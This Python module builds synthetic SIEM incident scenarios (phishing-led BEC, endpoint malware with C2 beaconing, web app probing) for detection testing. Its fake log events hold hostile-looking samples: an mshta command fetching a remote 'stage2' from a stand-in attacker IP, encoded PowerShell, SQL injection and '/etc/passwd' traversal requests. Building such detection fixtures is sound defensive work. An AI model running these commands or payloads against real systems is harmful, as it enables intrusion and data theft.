"""Prerecorded defensive incident scenarios for the digital twin.

Each scenario is an ordered set of cross-lab events that reference shared twin
entities (a target employee, their workstation, the attacker IP). Because the events
share the attacker ``source_ip``, the SIEM's existing correlation engine groups the
resulting alerts into a SINGLE unified incident spanning email, identity, web, file
analysis and other SIEM sources.

Every event is tagged ``synthetic: true`` and ``twin_scenario: <id>``. These are
replayed through the normal ingest → detect → correlate pipeline (never live attacks).
"""

from __future__ import annotations

from app.twin.schema import ATTACKER_IP, Department, Enterprise, Scenario, ScenarioEvent

_BASE_TS = "2026-12-20T09:00:00Z"


def _ts(offset: int) -> str:
    # simple fixed-date timestamps; offset in seconds within the hour
    mm, ss = divmod(offset, 60)
    return f"2026-12-20T09:{mm:02d}:{ss:02d}Z"


def _tag(raw: dict, scenario_id: str) -> dict:
    raw = dict(raw)
    raw["synthetic"] = True
    raw["twin_scenario"] = scenario_id
    return raw


def _pick(enterprise: Enterprise, dept: Department):
    emp = next((e for e in enterprise.employees if e.department == dept), enterprise.employees[0])
    return emp


def finance_bec(enterprise: Enterprise) -> Scenario:
    sid = "CSE-SCN-01"
    victim = _pick(enterprise, Department.finance)
    host = victim.workstation
    hr_app = next((a.name for a in enterprise.assets if a.name.startswith("hr.")), f"hr.{enterprise.domain}")
    ip = ATTACKER_IP
    events = [
        ScenarioEvent(step=1, source_type="email", offset_seconds=0, note="Phishing email to finance user", raw=_tag({
            "timestamp": _ts(0), "verdict": "phishing", "sender": "accounts@c0rpbank-secure.test",
            "sender_domain": "c0rpbank-secure.test", "recipient": victim.email,
            "subject": "URGENT: wire approval required", "url": "http://203.0.113.66/verify",
            "src_ip": ip, "spf": "fail", "dkim": "none", "dmarc": "fail",
        }, sid)),
        ScenarioEvent(step=2, source_type="windows", offset_seconds=120, note="Failed logon from attacker IP", raw=_tag({
            "EventID": "4625", "TimeCreated": _ts(120), "Computer": host,
            "TargetUserName": victim.username, "IpAddress": ip,
            "Message": "An account failed to log on.",
        }, sid)),
        ScenarioEvent(step=3, source_type="windows", offset_seconds=180, note="Successful logon from attacker IP", raw=_tag({
            "EventID": "4624", "TimeCreated": _ts(180), "Computer": host,
            "TargetUserName": victim.username, "IpAddress": ip,
            "Message": "An account was successfully logged on.",
        }, sid)),
        ScenarioEvent(step=4, source_type="sysmon", offset_seconds=240, note="Encoded PowerShell on victim host", raw=_tag({
            "EventID": "1", "UtcTime": _ts(240), "Computer": host, "User": victim.username,
            "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            "CommandLine": "powershell.exe -enc ZQBjAGgAbwAgAGgAaQA=", "SourceIp": ip,
            "ParentImage": "C:\\Windows\\System32\\cmd.exe",
        }, sid)),
        ScenarioEvent(step=5, source_type="file", offset_seconds=300, note="Malicious attachment analysed (L5)", raw=_tag({
            "timestamp": _ts(300), "verdict": "malicious", "filename": "wire_instructions.docm",
            "sha256": "c0ffee" + "0" * 58, "file_type": "office_ooxml", "entropy": 7.4,
            "risk_score": 90, "yara_rule_count": 1, "yara_rules": "suspicious_macro",
            "host": host, "src_ip": ip,
        }, sid)),
        ScenarioEvent(step=6, source_type="nginx", offset_seconds=360, note="SQLi against HR app from attacker IP",
                      raw={}),  # text source — rendered below
        ScenarioEvent(step=7, source_type="cloud", offset_seconds=420, note="Cloud console login (root) from attacker IP",
                      raw=_tag({
                          "eventTime": _ts(420), "eventName": "ConsoleLogin", "eventSource": "signin.cloud",
                          "awsRegion": "cse-region-1", "sourceIPAddress": ip,
                          "userIdentity": {"userName": "root-breakglass"},
                      }, sid)),
    ]
    # nginx is a text source: store the raw log line in `note`-adjacent field via raw["_line"]
    events[5].raw = {"_line": (
        f'{ip} - - [20/Dec/2026:09:06:00 +0000] "GET /login?user=1+union+select+password+from+users '
        f'HTTP/1.1" 200 512 "-" "sqlmap/1.7"'
    ), "twin_scenario": sid, "synthetic": True, "_host": hr_app}
    return Scenario(
        scenario_id=sid, name="Finance BEC → credential use → data access",
        description=(
            f"A business-email-compromise phish targets {victim.email}; the attacker ({ip}) then "
            f"authenticates to {host}, runs encoded PowerShell, a malicious macro document is analysed, "
            f"a SQLi probe hits {hr_app}, and a cloud console login follows. All events share the attacker "
            "IP and correlate into one incident spanning email + identity + web + file + cloud."
        ),
        attack_techniques=["T1566.002", "T1110", "T1059.001", "T1204.002", "T1190", "T1078.004"],
        entities={"victim": victim.emp_id, "victim_user": victim.username, "host": host,
                  "attacker_ip": ip, "web_app": hr_app},
        events=events, lab_scans=["phishing", "malware"],
    )


def endpoint_malware(enterprise: Enterprise) -> Scenario:
    sid = "CSE-SCN-02"
    victim = _pick(enterprise, Department.engineering)
    host = victim.workstation
    ip = "203.0.113.77"
    events = [
        ScenarioEvent(step=1, source_type="file", offset_seconds=0, note="Dropper analysed (L5)", raw=_tag({
            "timestamp": _ts(0), "verdict": "malicious", "filename": "update.js",
            "sha256": "bad" + "0" * 61, "file_type": "script", "entropy": 5.3, "risk_score": 100,
            "yara_rule_count": 1, "yara_rules": "suspicious_script_constructs", "host": host, "src_ip": ip,
        }, sid)),
        ScenarioEvent(step=2, source_type="sysmon", offset_seconds=60, note="LOLBin from temp", raw=_tag({
            "EventID": "1", "UtcTime": _ts(60), "Computer": host, "User": victim.username,
            "Image": "C:\\Users\\Public\\AppData\\Local\\Temp\\mshta.exe",
            "CommandLine": "mshta.exe http://203.0.113.77/stage2", "SourceIp": ip,
            "ParentImage": "C:\\Windows\\System32\\wscript.exe",
        }, sid)),
        ScenarioEvent(step=3, source_type="sysmon", offset_seconds=120, note="C2 network connect", raw=_tag({
            "EventID": "3", "UtcTime": _ts(120), "Computer": host, "User": victim.username,
            "Image": "C:\\Users\\Public\\AppData\\Local\\Temp\\mshta.exe",
            "DestinationIp": ip, "DestinationPort": 4444, "SourceIp": ip,
        }, sid)),
        ScenarioEvent(step=4, source_type="firewall", offset_seconds=180, note="Outbound to C2 denied", raw=_tag({
            "timestamp": _ts(180), "action": "deny", "host": host, "src_ip": ip,
            "dst_ip": ip, "dst_port": 445, "proto": "tcp",
        }, sid)),
    ]
    return Scenario(
        scenario_id=sid, name="Endpoint malware → persistence → C2",
        description=(
            f"A malicious script is analysed on {host}; a LOLBin executes from Temp, beacons to {ip}, "
            "and the firewall denies lateral movement. Correlates into one endpoint incident."
        ),
        attack_techniques=["T1204.002", "T1218.005", "T1071.001", "T1021"],
        entities={"victim": victim.emp_id, "victim_user": victim.username, "host": host, "attacker_ip": ip},
        events=events, lab_scans=["malware"],
    )


def web_app_attack(enterprise: Enterprise) -> Scenario:
    sid = "CSE-SCN-03"
    store = next((a.name for a in enterprise.assets if a.name.startswith("store.")), f"store.{enterprise.domain}")
    ip = "198.51.100.23"
    events = [
        ScenarioEvent(step=1, source_type="nginx", offset_seconds=0, note="Path traversal probe", raw={
            "_line": f'{ip} - - [20/Dec/2026:09:00:00 +0000] "GET /../../etc/passwd HTTP/1.1" 404 120 "-" "nikto"',
            "twin_scenario": sid, "synthetic": True, "_host": store,
        }),
        ScenarioEvent(step=2, source_type="nginx", offset_seconds=30, note="SQLi probe", raw={
            "_line": f'{ip} - - [20/Dec/2026:09:00:30 +0000] "GET /p?id=1+union+select+1,2 HTTP/1.1" 200 900 "-" "sqlmap"',
            "twin_scenario": sid, "synthetic": True, "_host": store,
        }),
        ScenarioEvent(step=3, source_type="firewall", offset_seconds=90, note="Scanner denied", raw=_tag({
            "timestamp": _ts(90), "action": "deny", "host": store, "src_ip": ip,
            "dst_ip": "10.10.250.14", "dst_port": 22, "proto": "tcp",
        }, sid)),
    ]
    return Scenario(
        scenario_id=sid, name="Internet-facing web app attack",
        description=(
            f"An external scanner ({ip}) probes {store} for path traversal and SQLi; the firewall denies "
            "an SSH follow-up. Correlates into one web-attack incident."
        ),
        attack_techniques=["T1190", "T1046"],
        entities={"web_app": store, "attacker_ip": ip},
        events=events, lab_scans=[],
    )


def build_scenarios(enterprise: Enterprise) -> list[Scenario]:
    return [finance_bec(enterprise), endpoint_malware(enterprise), web_app_attack(enterprise)]
